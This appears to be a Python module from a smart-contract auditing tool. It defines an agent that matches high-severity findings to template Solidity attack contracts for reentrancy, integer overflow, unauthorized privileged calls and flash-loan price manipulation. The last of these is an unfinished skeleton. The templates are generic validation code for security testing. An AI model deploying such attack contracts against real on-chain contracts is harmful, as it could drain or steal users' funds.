"""
PoA 智能体 - 攻击验证（Proof of Attack）
"""
import logging
from typing import Dict, List, Any, Optional

from .base_agent import AnalysisAgent, AgentResult, AgentStatus, AgentPriority

log = logging.getLogger(__name__)


class PoAAgent(AnalysisAgent):
    """PoA 智能体 - 生成攻击验证代码"""
    
    def __init__(self):
        super().__init__(
            name="PoAAgent",
            priority=AgentPriority.LOW,
            timeout=120,
            enable_cache=False  # PoA 不缓存
        )
    
    async def analyze(self, context: Dict[str, Any]) -> AgentResult:
        """
        生成攻击验证代码
        
        Args:
            context: 包含 agent_results（其他智能体的发现）
        
        Returns:
            AgentResult 包含 PoA 代码
        """
        agent_results = context.get('agent_results', [])
        
        if not agent_results:
            return AgentResult(
                agent_name=self.name,
                status=AgentStatus.FAILED,
                findings=[],
                metadata={},
                duration=0,
                error="无其他智能体结果"
            )
        
        # 收集所有高危漏洞
        critical_findings = []
        for result in agent_results:
            if result.status == AgentStatus.COMPLETED:
                for finding in result.findings:
                    if finding.get('severity') in ['critical', 'high']:
                        critical_findings.append(finding)
        
        if not critical_findings:
            log.info(f"[{self.name}] 无高危漏洞，跳过 PoA 生成")
            return AgentResult(
                agent_name=self.name,
                status=AgentStatus.COMPLETED,
                findings=[],
                metadata={'poa_generated': False},
                duration=0
            )
        
        log.info(f"[{self.name}] 为 {len(critical_findings)} 个高危漏洞生成 PoA...")
        
        # 生成 PoA 代码
        poa_codes = []
        for finding in critical_findings:
            poa_code = self._generate_poa(finding)
            if poa_code:
                poa_codes.append({
                    'rule_id': finding['rule_id'],
                    'severity': finding['severity'],
                    'poa_code': poa_code,
                    'description': f"PoA for {finding['rule_id']}"
                })
        
        result = AgentResult(
            agent_name=self.name,
            status=AgentStatus.COMPLETED,
            findings=poa_codes,
            metadata={
                'poa_generated': True,
                'total_poa': len(poa_codes)
            },
            duration=0
        )
        
        return result
    
    def _generate_poa(self, finding: Dict) -> Optional[str]:
        """
        为特定漏洞生成 PoA 代码
        
        Args:
            finding: 漏洞信息
        
        Returns:
            PoA 代码或 None
        """
        rule_id = finding.get('rule_id', '')
        
        # 重入攻击 PoA
        if 'reentrancy' in rule_id.lower():
            return self._generate_reentrancy_poa()
        
        # 整数溢出 PoA
        elif 'overflow' in rule_id.lower() or 'underflow' in rule_id.lower():
            return self._generate_overflow_poa()
        
        # 访问控制 PoA
        elif 'access' in rule_id.lower() or 'authorization' in rule_id.lower():
            return self._generate_access_control_poa()
        
        # 价格操纵 PoA
        elif 'price' in rule_id.lower() and 'manipulation' in rule_id.lower():
            return self._generate_price_manipulation_poa()
        
        return None
    
    def _generate_reentrancy_poa(self) -> str:
        """生成重入攻击 PoA"""
        return '''
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnerable {
    function withdraw() external;
}

contract ReentrancyAttack {
    IVulnerable public target;
    uint256 public attackCount;
    
    constructor(address _target) {
        target = IVulnerable(_target);
    }
    
    function attack() external payable {
        target.withdraw();
    }
    
    receive() external payable {
        if (attackCount < 5) {
            attackCount++;
            target.withdraw();
        }
    }
}
'''
    
    def _generate_overflow_poa(self) -> str:
        """生成整数溢出 PoA"""
        return '''
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnerable {
    function transfer(address to, uint256 amount) external;
}

contract OverflowAttack {
    IVulnerable public target;
    
    constructor(address _target) {
        target = IVulnerable(_target);
    }
    
    function attack() external {
        // 尝试触发溢出
        uint256 maxUint = type(uint256).max;
        target.transfer(address(this), maxUint);
    }
}
'''
    
    def _generate_access_control_poa(self) -> str:
        """生成访问控制 PoA"""
        return '''
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnerable {
    function privilegedFunction() external;
}

contract AccessControlAttack {
    IVulnerable public target;
    
    constructor(address _target) {
        target = IVulnerable(_target);
    }
    
    function attack() external {
        // 尝试未授权调用
        target.privilegedFunction();
    }
}
'''
    
    def _generate_price_manipulation_poa(self) -> str:
        """生成价格操纵 PoA"""
        return '''
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnerable {
    function swap(uint256 amountIn) external;
}

interface IFlashLoan {
    function flashLoan(uint256 amount) external;
}

contract PriceManipulationAttack {
    IVulnerable public target;
    IFlashLoan public flashLoan;
    
    constructor(address _target, address _flashLoan) {
        target = IVulnerable(_target);
        flashLoan = IFlashLoan(_flashLoan);
    }
    
    function attack() external {
        // 1. 闪电贷
        flashLoan.flashLoan(1000000 ether);
    }
    
    function onFlashLoan(uint256 amount) external {
        // 2. 操纵价格
        target.swap(amount);
        
        // 3. 套利
        // ...
        
        // 4. 归还闪电贷
    }
}
'''


# 使用示例
if __name__ == "__main__":
    import asyncio
    from .base_agent import AgentResult, AgentStatus
    
    async def main():
        agent = PoAAgent()
        
        # 模拟其他智能体结果
        mock_results = [
            AgentResult(
                agent_name="StaticAgent",
                status=AgentStatus.COMPLETED,
                findings=[
                    {
                        'rule_id': 'reentrancy',
                        'severity': 'critical',
                        'description': '重入攻击风险'
                    }
                ],
                metadata={},
                duration=5.0
            )
        ]
        
        context = {
            'agent_results': mock_results
        }
        
        result = await agent.execute(context)
        
        print(f"状态: {result.status.value}")
        print(f"生成 PoA: {len(result.findings)} 个")
        
        if result.findings:
            print(f"\nPoA 代码示例:")
            print(result.findings[0]['poa_code'][:200] + "...")
    
    asyncio.run(main())
